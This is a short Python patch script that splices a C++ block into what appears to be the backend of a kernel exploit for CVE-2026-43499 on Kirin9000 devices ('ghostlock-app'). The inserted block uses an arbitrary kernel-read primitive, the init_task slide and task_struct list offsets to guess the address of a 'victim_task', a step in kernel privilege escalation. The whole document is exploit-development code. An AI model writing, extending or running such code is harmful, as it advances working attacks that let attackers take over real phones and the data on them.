#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""GLK_TASK_LOW32 (v2): insert *after* the victim_task declaration."""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

ANCHOR = '            uintptr_t victim_task = child_task;'
assert ANCHOR in s

BLOCK = ANCHOR + '''
            /* One-read variant: tasks.prev is one hop from the tail of the
             * circular list and fork() list_add_tail()s, so its low 32 bits
             * identify the newest task; the high 32 bits are borrowed from
             * perf's leak (same boot, both are slab-resident task_structs). */
            if (std::getenv("GLK_TASK_LOW32") != nullptr) {
                const uintptr_t init_task_alias = ghostlock::profile::slide_init_task();
                const uint32_t lo = kread32(init_task_alias + 0x540);
                const uintptr_t hi = child_task & ~static_cast<uintptr_t>(0xffffffffULL);
                const uintptr_t cand = (hi | lo) - 0x538;
                pr_info("L5 low32: lo=0x%08x hi=0x%016zx cand=0x%016zx\\n",
                        lo, hi, cand);
                if ((cand >> 40) == 0xffffffULL && lo != 0xffffffffU) {
                    victim_task = cand;
                    pr_success("L5 low32: trying task 0x%016zx\\n", cand);
                } else {
                    pr_warning("L5 low32: implausible candidate, keeping child_task\\n");
                }
            }
'''
s = s.replace(ANCHOR, BLOCK, 1)
io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('GLK_TASK_LOW32 v2 added')
